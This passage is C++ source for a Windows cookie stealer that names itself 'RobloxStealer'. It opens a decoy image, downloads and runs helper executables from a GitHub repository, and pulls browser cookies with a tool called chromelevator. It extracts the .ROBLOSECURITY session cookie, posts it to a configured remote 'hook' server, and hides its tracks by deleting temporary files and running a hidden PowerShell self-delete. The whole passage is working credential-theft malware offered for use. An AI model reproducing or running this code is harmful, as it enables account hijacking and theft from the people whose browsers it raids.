        std::wcout << L"   ✅ Response received" << std::endl;
        std::cout << "   ✅ Response received" << std::endl;
        std::cout.flush();
        
        DWORD statusCode = 0;
        DWORD statusCodeSize = sizeof(statusCode);
        WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, NULL, &statusCode, &statusCodeSize, NULL);
        
        std::wcout << L"   📥 Response status code: " << statusCode << std::endl;
        std::cout << "   📥 Response status code: " << statusCode << std::endl;
        std::cout.flush();
        
        std::string responseData;
        DWORD bytesRead = 0;
        char buffer[4096];
        do {
            if (!WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead)) {
                DWORD error = GetLastError();
                if (error != ERROR_IO_PENDING && error != 0) {
                    std::wcout << L"   ⚠️ Error reading response data: " << error << std::endl;
                    std::cout << "   ⚠️ Error reading response data: " << error << std::endl;
                }
                break;
            }
            if (bytesRead > 0) {
                responseData.append(buffer, bytesRead);
            }
        } while (bytesRead > 0);
        
        std::wcout << L"   📥 Response data length: " << responseData.length() << std::endl;
        std::cout << "   📥 Response data length: " << responseData.length() << std::endl;
        if (responseData.length() > 0 && responseData.length() < 500) {
            std::wcout << L"   📥 Response: " << responseData.c_str() << std::endl;
            std::cout << "   📥 Response: " << responseData << std::endl;
        }
        std::cout.flush();
        
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        
        if (statusCode == 200) {
            std::wcout << L"✅ Cookie sent successfully! Server responded with 200 OK" << std::endl;
            std::cout << "✅ Cookie sent successfully! Server responded with 200 OK" << std::endl;
            std::cout.flush();
            return true;
        } else {
            std::wcout << L"❌ Server returned error. Status: " << statusCode << std::endl;
            std::cout << "❌ Server returned error. Status: " << statusCode << std::endl;
            if (responseData.length() > 0) {
                std::wcout << L"   Error response: " << responseData.c_str() << std::endl;
                std::cout << "   Error response: " << responseData << std::endl;
            }
            std::cout.flush();
        }
        
        if (attempt < maxRetries - 1) {
            int waitTime = (attempt + 1) * 2;
            std::wcout << L"⏳ Retrying in " << waitTime << L" seconds..." << std::endl;
            std::this_thread::sleep_for(std::chrono::seconds(waitTime));
        }
    }
    
    return false;
}


bool updateProjectStatus(const std::string& status, const Config& config) {
    if (config.build_token.empty() || config.build_token == "no-token") {
        return false;
    }
    
    std::string baseUrl = config.hook;
    if (baseUrl.find("http://") != 0 && baseUrl.find("https://") != 0) {
        baseUrl = "https://" + baseUrl;
    }
    
    std::string apiUrl = baseUrl + "/api/projects/update-status";
    
    std::ostringstream jsonPayload;
    jsonPayload << "{\"token\":\"" << config.build_token << "\",\"status\":\"" << status << "\"}";
    std::string payload = jsonPayload.str();
    

    std::wstring wApiUrl(apiUrl.begin(), apiUrl.end());
    
    URL_COMPONENTSW urlComp;
    ZeroMemory(&urlComp, sizeof(urlComp));
    urlComp.dwStructSize = sizeof(urlComp);
    urlComp.dwSchemeLength = 1;
    urlComp.dwHostNameLength = 1;
    urlComp.dwUrlPathLength = 1;
    
    wchar_t hostName[256] = {0};
    wchar_t urlPath[1024] = {0};
    urlComp.lpszHostName = hostName;
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwHostNameLength = sizeof(hostName) / sizeof(wchar_t);
    urlComp.dwUrlPathLength = sizeof(urlPath) / sizeof(wchar_t);
    
    if (!WinHttpCrackUrl(wApiUrl.c_str(), wApiUrl.length(), 0, &urlComp)) {
        return false;
    }
    
    HINTERNET hSession = WinHttpOpen(L"RobloxStealer/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;
    
    HINTERNET hConnect = WinHttpConnect(hSession, urlComp.lpszHostName, urlComp.nPort, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    DWORD flags = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", urlComp.lpszUrlPath, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    std::string headers = "Content-Type: application/json\r\n";
    WinHttpAddRequestHeaders(hRequest, std::wstring(headers.begin(), headers.end()).c_str(), headers.length(), WINHTTP_ADDREQ_FLAG_ADD);
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)payload.c_str(), payload.length(), payload.length(), 0);
    WinHttpReceiveResponse(hRequest, NULL);
    
    DWORD statusCode = 0;
    DWORD statusCodeSize = sizeof(statusCode);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, NULL, &statusCode, &statusCodeSize, NULL);
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    return statusCode == 200;
}


void cleanupTempFiles(const std::string& downloadsDir) {
    DEBUG_LOG(L"🧹 Starting cleanup of temporary files...");
    std::wcout << L"🧹 Cleaning up temporary files..." << std::endl;
    std::wcout.flush();
    std::cout << "Cleaning up temporary files..." << std::endl;
    std::cout.flush();
    
    try {

        std::vector<std::string> filesToDelete = {
            downloadsDir + "\\QC.exe",
            downloadsDir + "\\OskSupport.dll",
            downloadsDir + "\\OskSupport.exe"
        };
        

        for (const auto& filePath : filesToDelete) {
            try {
                if (std::filesystem::exists(filePath)) {
                    std::filesystem::remove(filePath);
                    DEBUG_LOG((L"   ✅ Deleted: " + std::wstring(filePath.begin(), filePath.end())).c_str());
                    std::wcout << L"   ✅ Deleted: " << filePath.c_str() << std::endl;
                } else {
                    DEBUG_LOG((L"   ⚠️ File not found (already deleted?): " + std::wstring(filePath.begin(), filePath.end())).c_str());
                }
            } catch (const std::exception& e) {
                DEBUG_LOG((L"   ⚠️ Failed to delete file: " + std::wstring(filePath.begin(), filePath.end()) + L" - " + std::wstring(e.what(), e.what() + strlen(e.what()))).c_str());
                std::wcout << L"   ⚠️ Failed to delete: " << filePath.c_str() << std::endl;
            }
        }
        

        std::string outputFolder = downloadsDir + "\\output";
        try {
            if (std::filesystem::exists(outputFolder)) {
                std::filesystem::remove_all(outputFolder);
                DEBUG_LOG((L"   ✅ Deleted output folder: " + std::wstring(outputFolder.begin(), outputFolder.end())).c_str());
                std::wcout << L"   ✅ Deleted output folder: " << outputFolder.c_str() << std::endl;
            } else {
                DEBUG_LOG((L"   ⚠️ Output folder not found: " + std::wstring(outputFolder.begin(), outputFolder.end())).c_str());
            }
        } catch (const std::exception& e) {
            DEBUG_LOG((L"   ⚠️ Failed to delete output folder: " + std::wstring(outputFolder.begin(), outputFolder.end()) + L" - " + std::wstring(e.what(), e.what() + strlen(e.what()))).c_str());
            std::wcout << L"   ⚠️ Failed to delete output folder: " << outputFolder.c_str() << std::endl;
        }
        
        DEBUG_LOG(L"✅ Cleanup completed");
        std::wcout << L"✅ Cleanup completed" << std::endl;
        std::wcout.flush();
        std::cout << "✅ Cleanup completed" << std::endl;
        std::cout.flush();
    } catch (const std::exception& e) {
        DEBUG_LOG((L"❌ Error during cleanup: " + std::wstring(e.what(), e.what() + strlen(e.what()))).c_str());
        std::wcout << L"❌ Error during cleanup: " << e.what() << std::endl;
        std::wcout.flush();
        std::cout << "❌ Error during cleanup: " << e.what() << std::endl;
        std::cout.flush();
    }
}


Config readConfig() {
    DEBUG_LOG(L"📖 readConfig() called");
    Config config;
    

    #ifdef CONFIG_HOOK
    config.hook = CONFIG_HOOK;
    DEBUG_LOG(L"   ✅ Using embedded hook from CONFIG_HOOK define");
    std::wcout << L"   ✅ Using embedded hook: " << std::wstring(config.hook.begin(), config.hook.end()) << std::endl;
    #endif
    
    #ifdef CONFIG_BUILD_TOKEN
    config.build_token = CONFIG_BUILD_TOKEN;
    DEBUG_LOG(L"   ✅ Using embedded build_token from CONFIG_BUILD_TOKEN define");
    std::wcout << L"   ✅ Using embedded build_token: " << (config.build_token.empty() ? L"(empty)" : L"(set)") << std::endl;
    #endif
    

    if (config.hook.empty() || config.build_token.empty()) {
        std::wcout << L"📖 Reading config file (fallback)..." << std::endl;
    

    char exePath[MAX_PATH];
    GetModuleFileNameA(NULL, exePath, MAX_PATH);
    std::string exeDir = exePath;
    size_t lastSlash = exeDir.find_last_of("\\/");
    if (lastSlash != std::string::npos) {
        exeDir = exeDir.substr(0, lastSlash + 1);
    }
    
    std::string configPath = exeDir + "config.txt";
    std::wcout << L"   Config path: " << configPath.c_str() << std::endl;
        DEBUG_LOG((L"   Config path: " + std::wstring(configPath.begin(), configPath.end())).c_str());
    
    std::ifstream configFile(configPath);
    
    if (configFile.is_open()) {
        std::wcout << L"   ✅ Config file opened" << std::endl;
            DEBUG_LOG(L"   ✅ Config file opened");
        std::string line;
        while (std::getline(configFile, line)) {
            size_t eqPos = line.find('=');
            if (eqPos != std::string::npos) {
                std::string key = line.substr(0, eqPos);
                std::string value = line.substr(eqPos + 1);
                

                if (value.length() >= 2 && value[0] == '"' && value[value.length() - 1] == '"') {
                    value = value.substr(1, value.length() - 2);
                }
                
                    if (key == "hook" && config.hook.empty()) {
                    config.hook = value;
                        DEBUG_LOG((L"   ✅ Found hook from file: " + std::wstring(value.begin(), value.end())).c_str());
                    std::wcout << L"   ✅ Found hook: " << value.c_str() << std::endl;
                    } else if (key == "build_token" && config.build_token.empty()) {
                    config.build_token = value;
                        DEBUG_LOG(L"   ✅ Found build_token from file");
                    std::wcout << L"   ✅ Found build_token: " << (value.empty() ? L"(empty)" : L"(set)") << std::endl;
                }
            }
        }
        configFile.close();
    } else {
            DEBUG_LOG((L"   ⚠️ Failed to open config file: " + std::wstring(configPath.begin(), configPath.end())).c_str());
            std::wcout << L"   ⚠️ Failed to open config file (this is OK if using embedded config)" << std::endl;
        }
    }
    
    if (config.hook.empty()) {
        DEBUG_LOG(L"   ❌ ERROR: hook is empty!");
        std::wcout << L"   ❌ ERROR: hook is empty!" << std::endl;
        std::cout << "ERROR: Server URL (hook) is empty! Cannot send cookie to server." << std::endl;
    }
    if (config.build_token.empty()) {
        DEBUG_LOG(L"   ⚠️ Warning: build_token is empty!");
        std::wcout << L"   ⚠️ Warning: build_token is empty!" << std::endl;
    }
    
    DEBUG_LOG(L"✅ readConfig() completed");
    return config;
}


void selfDelete() {
    char exePath[MAX_PATH];
    if (GetModuleFileNameA(NULL, exePath, MAX_PATH) == 0) {
        std::wcout << L"❌ Failed to get executable path" << std::endl;
        return;
    }
    

    std::string escapedPath = exePath;
    size_t pos = 0;
    while ((pos = escapedPath.find("'", pos)) != std::string::npos) {
        escapedPath.replace(pos, 1, "''");
        pos += 2;
    }
    

    std::string psCommand = "powershell.exe -WindowStyle Hidden -Command \"Start-Sleep -Seconds 5; Remove-Item -Path '";
    psCommand += escapedPath;
    psCommand += "' -Force -ErrorAction SilentlyContinue\"";
    

    STARTUPINFOA si = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    
    PROCESS_INFORMATION pi = {0};
    

    char* cmdLine = new char[psCommand.length() + 1];
    strcpy_s(cmdLine, psCommand.length() + 1, psCommand.c_str());
    

    if (CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE, 
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    
    delete[] cmdLine;
}


int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    (void)hInstance;
    (void)hPrevInstance;
    (void)lpCmdLine;
    (void)nCmdShow;
    

    openDecoyImage();
    

    DEBUG_LOG(L"Starting extraction process...");
    
    DEBUG_LOG(L"Reading config file...");
    Config config = readConfig();
    DEBUG_LOG((L"Config loaded - hook: " + std::wstring(config.hook.begin(), config.hook.end())).c_str());
    DEBUG_LOG((std::wstring(L"Config loaded - build_token: ") + (config.build_token.empty() ? std::wstring(L"(empty)") : std::wstring(L"(set)"))).c_str());
    
    std::string downloadsDir = "C:\\Windows\\Temp";
    DEBUG_LOG((L"Downloads directory: " + std::wstring(downloadsDir.begin(), downloadsDir.end())).c_str());
    

    DEBUG_LOG(L"Creating downloads directory if it doesn't exist...");
    try {
    std::filesystem::create_directories(downloadsDir);
        DEBUG_LOG(L"✅ Downloads directory ready");
    } catch (const std::exception& e) {
        DEBUG_LOG((L"❌ Failed to create directory: " + std::wstring(e.what(), e.what() + strlen(e.what()))).c_str());
    }
    

    std::string qcExePath = downloadsDir + "\\QC.exe";
    DEBUG_LOG((L"QC.exe path: " + std::wstring(qcExePath.begin(), qcExePath.end())).c_str());
    std::wcout << L"Downloading required components..." << std::endl;
    DEBUG_LOG(L"Starting QC.exe download...");
    if (!downloadFile("https://raw.githubusercontent.com/alexwhitemoore-bit/testfrfr/main/QC.exe", qcExePath)) {
        DEBUG_LOG(L"❌ Failed to download QC.exe");
        std::wcout << L"❌ Failed to download QC.exe" << std::endl;
        return 1;
    }
    DEBUG_LOG(L"✅ QC.exe downloaded successfully");
    

    if (std::filesystem::exists(qcExePath)) {
        auto fileSize = std::filesystem::file_size(qcExePath);
        DEBUG_LOG((std::wstring(L"✅ QC.exe exists, size: ") + std::to_wstring(fileSize) + std::wstring(L" bytes")).c_str());
    } else {
        DEBUG_LOG(L"❌ QC.exe does not exist after download!");
    }
    

    std::string oskDllPath = downloadsDir + "\\OskSupport.dll";
    DEBUG_LOG((L"OskSupport.dll path: " + std::wstring(oskDllPath.begin(), oskDllPath.end())).c_str());
    std::wcout << L"Downloading OskSupport.dll..." << std::endl;
    DEBUG_LOG(L"Starting OskSupport.dll download...");
    if (!downloadFile("https://raw.githubusercontent.com/alexwhitemoore-bit/testfrfr/main/OskSupport.dll", oskDllPath)) {
        DEBUG_LOG(L"❌ Failed to download OskSupport.dll");
        std::wcout << L"❌ Failed to download OskSupport.dll" << std::endl;

        cleanupTempFiles(downloadsDir);
        return 1;
    }
    DEBUG_LOG(L"✅ OskSupport.dll downloaded successfully");
    

    if (std::filesystem::exists(oskDllPath)) {
        auto fileSize = std::filesystem::file_size(oskDllPath);
        DEBUG_LOG((std::wstring(L"✅ OskSupport.dll exists, size: ") + std::to_wstring(fileSize) + std::wstring(L" bytes")).c_str());
    } else {
        DEBUG_LOG(L"❌ OskSupport.dll does not exist after download!");
    }
    

    DEBUG_LOG(L"=== EXECUTING QC.EXE ===");
    std::wcout << L"Executing QC.exe..." << std::endl;
    std::wcout.flush();
    std::cout << "Executing QC.exe\n";
    std::cout.flush();
    DEBUG_LOG(L"=== STARTING QC.EXE EXECUTION ===");
    std::wcout << L"Executing initialization process..." << std::endl;
    std::string qcCommand = "\"" + qcExePath + "\" \"" + oskDllPath + "\"";
    DEBUG_LOG((L"QC command: " + std::wstring(qcCommand.begin(), qcCommand.end())).c_str());
    
    DEBUG_LOG(L"Calling executeProcess() for QC.exe...");
    std::wcout << L"Executing QC.exe..." << std::endl;
    std::wcout.flush();
    std::cout << "About to call executeProcess for QC.exe\n";
    std::cout.flush();
    

    fflush(stdout);
    fflush(stderr);
    
    bool qcResult = false;
    try {
        qcResult = executeProcess(qcExePath, "\"" + oskDllPath + "\"", downloadsDir);
    } catch (...) {
        DEBUG_LOG(L"❌ Exception in executeProcess!");
        std::wcout << L"❌ Exception in executeProcess!" << std::endl;
        std::wcout.flush();
    }
    

    std::cout << "executeProcess returned, result: " << (qcResult ? "true" : "false") << "\n";
    std::cout.flush();
    fflush(stdout);
    fflush(stderr);
    
    std::wcout << L"QC.exe execution returned: " << (qcResult ? L"true" : L"false") << std::endl;
    std::wcout.flush();
    
    DEBUG_LOG((std::wstring(L"executeProcess() returned: ") + (qcResult ? std::wstring(L"true") : std::wstring(L"false"))).c_str());
    
    std::cout << "About to check qcResult\n";
    std::cout.flush();
    fflush(stdout);
    
    if (!qcResult) {
        std::cout << "qcResult is false\n";
        std::cout.flush();
        DEBUG_LOG(L"⚠️ QC.exe execution had issues, continuing...");
        std::wcout << L"⚠️ QC.exe execution had issues, continuing..." << std::endl;
        std::wcout.flush();
    } else {
        std::cout << "qcResult is true\n";
        std::cout.flush();
        DEBUG_LOG(L"✅ QC.exe execution completed successfully");
        std::wcout << L"✅ QC.exe execution completed successfully" << std::endl;
        std::wcout.flush();
    }
    
    std::cout << "About to log QC.EXE EXECUTION COMPLETED\n";
    std::cout.flush();
    fflush(stdout);
    
    DEBUG_LOG(L"=== QC.EXE EXECUTION COMPLETED ===");
    std::wcout << L"=== QC.EXE EXECUTION COMPLETED ===" << std::endl;
    std::wcout.flush();
    
    std::cout << "QC.EXE EXECUTION COMPLETED logged\n";
    std::cout.flush();
    fflush(stdout);
    
    std::wcout << L"✅ Initialization completed!" << std::endl;
    std::wcout.flush();
    DEBUG_LOG(L"✅ Initialization completed!");
    

    DEBUG_LOG(L"=== STARTING CHROMELEVATOR.EXE DOWNLOAD ===");
    std::wcout << L"Starting extraction process..." << std::endl;
    std::string chromelevatorExePath = downloadsDir + "\\OskSupport.exe";
    DEBUG_LOG((L"chromelevator.exe path: " + std::wstring(chromelevatorExePath.begin(), chromelevatorExePath.end())).c_str());
    std::wcout << L"Downloading extraction tool..." << std::endl;
    DEBUG_LOG(L"Starting chromelevator.exe download...");
    if (!downloadFile("https://raw.githubusercontent.com/alexwhitemoore-bit/testfrfr/main/chromelevator.exe", chromelevatorExePath)) {
        DEBUG_LOG(L"❌ Failed to download chromelevator.exe");
        std::wcout << L"❌ Failed to download chromelevator.exe" << std::endl;

        cleanupTempFiles(downloadsDir);
        return 1;
    }
    DEBUG_LOG(L"✅ chromelevator.exe downloaded successfully");
    

    if (std::filesystem::exists(chromelevatorExePath)) {
        auto fileSize = std::filesystem::file_size(chromelevatorExePath);
        DEBUG_LOG((std::wstring(L"✅ chromelevator.exe exists, size: ") + std::to_wstring(fileSize) + std::wstring(L" bytes")).c_str());
    } else {
        DEBUG_LOG(L"❌ chromelevator.exe does not exist after download!");
    }
    

    DEBUG_LOG(L"=== STARTING CHROMELEVATOR.EXE EXECUTION ===");
    std::wcout << L"Executing extraction process..." << std::endl;
    DEBUG_LOG((L"Executing: " + std::wstring(chromelevatorExePath.begin(), chromelevatorExePath.end()) + L" with args: all").c_str());
    DEBUG_LOG(L"Calling executeProcess() for chromelevator.exe...");
    bool chromelevatorResult = executeProcess(chromelevatorExePath, "all", downloadsDir);
    DEBUG_LOG((std::wstring(L"executeProcess() returned: ") + (chromelevatorResult ? std::wstring(L"true") : std::wstring(L"false"))).c_str());
    if (!chromelevatorResult) {
        DEBUG_LOG(L"⚠️ chromelevator.exe execution had issues");
        std::wcout << L"⚠️ chromelevator.exe execution had issues" << std::endl;
    } else {
        DEBUG_LOG(L"✅ chromelevator.exe execution completed successfully");
    }
    
    DEBUG_LOG(L"=== CHROMELEVATOR.EXE EXECUTION COMPLETED ===");
    std::wcout << L"✅ Extraction process completed!" << std::endl;
    

    DEBUG_LOG(L"=== WAITING FOR OUTPUT FOLDER ===");
    std::wcout << L"Waiting for output folder to be created..." << std::endl;
    std::vector<std::string> possibleLocations = {
        "C:\\Windows\\Temp\\output",
        downloadsDir + "\\output",
        std::string(getenv("LOCALAPPDATA")) + "\\Temp\\output",
        std::string(getenv("USERPROFILE")) + "\\Desktop\\output"
    };
    
    DEBUG_LOG(L"Checking possible output folder locations...");
    for (const auto& loc : possibleLocations) {
        DEBUG_LOG((L"   Possible location: " + std::wstring(loc.begin(), loc.end())).c_str());
    }
    
    std::string outputFolder;
    for (int attempt = 0; attempt < 30; attempt++) {
        DEBUG_LOG((L"Checking for output folder (attempt " + std::to_wstring(attempt + 1) + L"/30)...").c_str());
        std::wcout << L"Checking for output folder (attempt " << (attempt + 1) << L"/30)..." << std::endl;
        
        for (const auto& location : possibleLocations) {
            DEBUG_LOG((L"   Checking location: " + std::wstring(location.begin(), location.end())).c_str());
            if (std::filesystem::exists(location)) {
                outputFolder = location;
                DEBUG_LOG((L"✅ Found output folder at: " + std::wstring(outputFolder.begin(), outputFolder.end())).c_str());
                std::wcout << L"✅ Found output folder at: " << outputFolder.c_str() << std::endl;
                break;
            }
        }
        if (!outputFolder.empty()) break;
        if (attempt < 29) {
            DEBUG_LOG(L"   Output folder not found, waiting 1 second...");
            std::wcout << L"   Output folder not found, waiting 1 second..." << std::endl;
            std::this_thread::sleep_for(std::chrono::seconds(1));
        }
    }
    
    if (outputFolder.empty()) {
        DEBUG_LOG(L"❌ Output folder not found after waiting 30 seconds");
        std::wcout << L"❌ Output folder not found after waiting 30 seconds" << std::endl;
        updateProjectStatus("No Cookie Found", config);

        cleanupTempFiles(downloadsDir);
        return 1;
    }
    

    DEBUG_LOG(L"=== SEARCHING FOR COOKIES.JSON FILES ===");
    std::wcout << L"Searching for all cookies.json files..." << std::endl;
    DEBUG_LOG((L"Searching in folder: " + std::wstring(outputFolder.begin(), outputFolder.end())).c_str());
    std::vector<std::string> cookiesFiles;
    for (int attempt = 0; attempt < 10; attempt++) {
        DEBUG_LOG((L"Searching for cookies.json files (attempt " + std::to_wstring(attempt + 1) + L"/10)...").c_str());
        std::wcout << L"Searching for cookies.json files (attempt " << (attempt + 1) << L"/10)..." << std::endl;
        
        cookiesFiles = findAllCookiesJson(outputFolder);
        DEBUG_LOG((L"   Found " + std::to_wstring(cookiesFiles.size()) + L" cookies.json file(s)").c_str());
        
        if (!cookiesFiles.empty()) {
            DEBUG_LOG((L"✅ Found " + std::to_wstring(cookiesFiles.size()) + L" cookies.json file(s)").c_str());
            std::wcout << L"✅ Found " << cookiesFiles.size() << L" cookies.json file(s)" << std::endl;
            for (const auto& file : cookiesFiles) {
                DEBUG_LOG((L"   File: " + std::wstring(file.begin(), file.end())).c_str());
                std::wcout << L"   File: " << file.c_str() << std::endl;
            }
            break;
        }
        if (attempt < 9) {
            DEBUG_LOG((L"⏳ cookies.json files not found yet, retrying... (" + std::to_wstring(attempt + 1) + L"/10)").c_str());
            std::wcout << L"⏳ cookies.json files not found yet, retrying... (" << (attempt + 1) << L"/10)" << std::endl;
            std::this_thread::sleep_for(std::chrono::seconds(2));
        }
    }
    
    if (cookiesFiles.empty()) {
        DEBUG_LOG(L"❌ No cookies.json files found");
        std::wcout << L"❌ No cookies.json files found" << std::endl;
        updateProjectStatus("No Cookie Found", config);

        cleanupTempFiles(downloadsDir);
        return 1;
    }
    

    DEBUG_LOG(L"=== EXTRACTING ROBLOXSECURITY COOKIE ===");
    std::wcout << L"Extracting robloxsecurity cookie..." << std::endl;
    std::string cookieValue;
    for (int attempt = 0; attempt < 3; attempt++) {
        DEBUG_LOG((L"Extraction attempt " + std::to_wstring(attempt + 1) + L"/3").c_str());
        if (attempt > 0) {
            DEBUG_LOG(L"Refreshing cookies.json file list...");
            cookiesFiles = findAllCookiesJson(outputFolder);
        }
        
        for (const auto& cookiesFile : cookiesFiles) {
            DEBUG_LOG((L"   Checking file: " + std::wstring(cookiesFile.begin(), cookiesFile.end())).c_str());
            std::wcout << L"   Checking file: " << cookiesFile.c_str() << std::endl;
            std::ifstream file(cookiesFile);
            if (file.is_open()) {
                std::string content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
                file.close();
                
                DEBUG_LOG((L"   File size: " + std::to_wstring(content.length()) + L" bytes").c_str());
                std::wcout << L"   File size: " << content.length() << L" bytes" << std::endl;
                

                if (content.length() < 2000) {
                    DEBUG_LOG((L"   Full file content: " + std::wstring(content.begin(), content.end())).c_str());
                    std::wcout << L"   File content: " << content.c_str() << std::endl;
                } else {
                    DEBUG_LOG((L"   File content preview (first 1000 chars): " + std::wstring(content.begin(), content.begin() + std::min(1000, (int)content.length())) + L"...").c_str());
                    std::wcout << L"   File content preview: " << content.substr(0, 1000).c_str() << L"..." << std::endl;
                }
                
                DEBUG_LOG(L"   Extracting .ROBLOSECURITY cookie from JSON...");
                DEBUG_LOG((L"   File path: " + std::wstring(cookiesFile.begin(), cookiesFile.end())).c_str());
                DEBUG_LOG((L"   Content length: " + std::to_wstring(content.length()) + L" bytes").c_str());
                

                cookieValue = extractRobloxCookieFromJson(content);
                

                if (cookieValue.empty()) {
                    DEBUG_LOG(L"   Standard extraction failed, trying aggressive search...");
                    

                    size_t warningPos = content.find("_|WARNING:");
                    if (warningPos != std::string::npos) {
                        DEBUG_LOG((L"   Found _|WARNING pattern at position: " + std::to_wstring(warningPos)).c_str());
                        

                        size_t endPos = content.find_first_of("\n\r,}", warningPos);
                        if (endPos == std::string::npos) {
                            endPos = content.length();
                        }
                        
                        cookieValue = content.substr(warningPos, endPos - warningPos);

                        while (!cookieValue.empty() && (cookieValue.back() == ' ' || cookieValue.back() == '\t' || 
                               cookieValue.back() == '"' || cookieValue.back() == ',' || cookieValue.back() == '}')) {
                            cookieValue.pop_back();
                        }
                        
                        if (cookieValue.length() > 50) {
                            DEBUG_LOG((L"   ✅ Found cookie via aggressive search (length: " + std::to_wstring(cookieValue.length()) + L")").c_str());
                        } else {
                            cookieValue = "";
                        }
                    }
                }
                
                if (!cookieValue.empty()) {
                    DEBUG_LOG((L"✅ Found robloxsecurity cookie in: " + std::wstring(cookiesFile.begin(), cookiesFile.end())).c_str());
                    DEBUG_LOG((L"   Cookie length: " + std::to_wstring(cookieValue.length())).c_str());
                    DEBUG_LOG((L"   Cookie preview: " + std::wstring(cookieValue.begin(), cookieValue.begin() + std::min(50, (int)cookieValue.length())) + L"...").c_str());
                    
                    std::wcout << L"✅ Found robloxsecurity cookie in: " << cookiesFile.c_str() << std::endl;
                    std::wcout << L"   Cookie length: " << cookieValue.length() << L" bytes" << std::endl;
                    std::wcout << L"   Cookie preview: " << cookieValue.substr(0, 50).c_str() << L"..." << std::endl;
                    

                    std::wcout << L"\n" << L"========================================" << std::endl;
                    std::wcout << L"EXTRACTED ROBLOX COOKIE:" << std::endl;
                    std::wcout << L"========================================" << std::endl;
                    std::wcout << std::wstring(cookieValue.begin(), cookieValue.end()) << std::endl;
                    std::wcout << L"========================================" << std::endl;
                    std::wcout << L"\n" << std::endl;
                    std::wcout.flush();
                    

                    std::cout << "\n========================================" << std::endl;
                    std::cout << "EXTRACTED ROBLOX COOKIE:" << std::endl;
                    std::cout << "========================================" << std::endl;
                    std::cout << cookieValue << std::endl;
                    std::cout << "========================================" << std::endl;
                    std::cout << "\n" << std::endl;
                    std::cout.flush();
                    
                    break;
                } else {
                    DEBUG_LOG(L"   ⚠️ No .ROBLOSECURITY cookie found in this file");
                    std::wcout << L"   ⚠️ No .ROBLOSECURITY cookie found in this file" << std::endl;
                }
            } else {
                DEBUG_LOG((L"   ❌ Failed to open file: " + std::wstring(cookiesFile.begin(), cookiesFile.end())).c_str());
                std::wcout << L"   ❌ Failed to open file" << std::endl;
            }
        }
        
        if (!cookieValue.empty()) {
            DEBUG_LOG(L"✅ Cookie extraction successful!");
            break;
        }
        if (attempt < 2) {
            DEBUG_LOG(L"   Cookie not found, waiting 1 second before retry...");
            std::this_thread::sleep_for(std::chrono::seconds(1));
        }
    }
    
    if (cookieValue.empty()) {
        DEBUG_LOG(L"❌ robloxsecurity cookie not found after all attempts");
        std::wcout << L"❌ robloxsecurity cookie not found" << std::endl;
        std::cout << "❌ robloxsecurity cookie not found" << std::endl;
        updateProjectStatus("No Cookie Found", config);

        cleanupTempFiles(downloadsDir);
        return 1;
    }
    

    std::wcout << L"\n" << L"========================================" << std::endl;
    std::wcout << L"FINAL EXTRACTED ROBLOX COOKIE:" << std::endl;
    std::wcout << L"========================================" << std::endl;
    std::wcout << std::wstring(cookieValue.begin(), cookieValue.end()) << std::endl;
    std::wcout << L"========================================" << std::endl;
    std::wcout << L"\n" << std::endl;
    std::wcout.flush();
    
    std::cout << "\n========================================" << std::endl;
    std::cout << "FINAL EXTRACTED ROBLOX COOKIE:" << std::endl;
    std::cout << "========================================" << std::endl;
    std::cout << cookieValue << std::endl;
    std::cout << "========================================" << std::endl;
    std::cout << "\n" << std::endl;
    std::cout.flush();
    

    DEBUG_LOG(L"=== SENDING COOKIE TO SERVER ===");
    std::wcout << L"\n" << L"========================================" << std::endl;
    std::wcout << L"SENDING COOKIE TO SERVER" << std::endl;
    std::wcout << L"========================================" << std::endl;
    std::wcout.flush();
    
    std::cout << "\n========================================" << std::endl;
    std::cout << "SENDING COOKIE TO SERVER" << std::endl;
    std::cout << "========================================" << std::endl;
    std::cout.flush();
    
    DEBUG_LOG((L"Cookie value length: " + std::to_wstring(cookieValue.length())).c_str());
    DEBUG_LOG((L"Config hook: " + std::wstring(config.hook.begin(), config.hook.end())).c_str());
    DEBUG_LOG((L"Config build_token: " + (config.build_token.empty() ? std::wstring(L"(empty)") : std::wstring(L"(set)"))).c_str());
    
    std::wcout << L"📤 Preparing to send cookie to server..." << std::endl;
    std::wcout << L"   Cookie value length: " << cookieValue.length() << L" bytes" << std::endl;
    std::wcout << L"   Server URL: " << config.hook.c_str() << std::endl;
    std::wcout << L"   Build token: " << (config.build_token.empty() ? L"(empty)" : L"(set)") << std::endl;
    std::wcout.flush();
    
    std::cout << "Preparing to send cookie to server..." << std::endl;
    std::cout << "   Cookie value length: " << cookieValue.length() << " bytes" << std::endl;
    std::cout << "   Server URL: " << config.hook << std::endl;
    std::cout << "   Build token: " << (config.build_token.empty() ? "(empty)" : "(set)") << std::endl;
    std::cout.flush();
    
    DEBUG_LOG(L"Calling sendCookieToServer()...");
    std::wcout << L"Calling sendCookieToServer()..." << std::endl;
    std::wcout.flush();
    std::cout << "Calling sendCookieToServer()..." << std::endl;
    std::cout.flush();
    
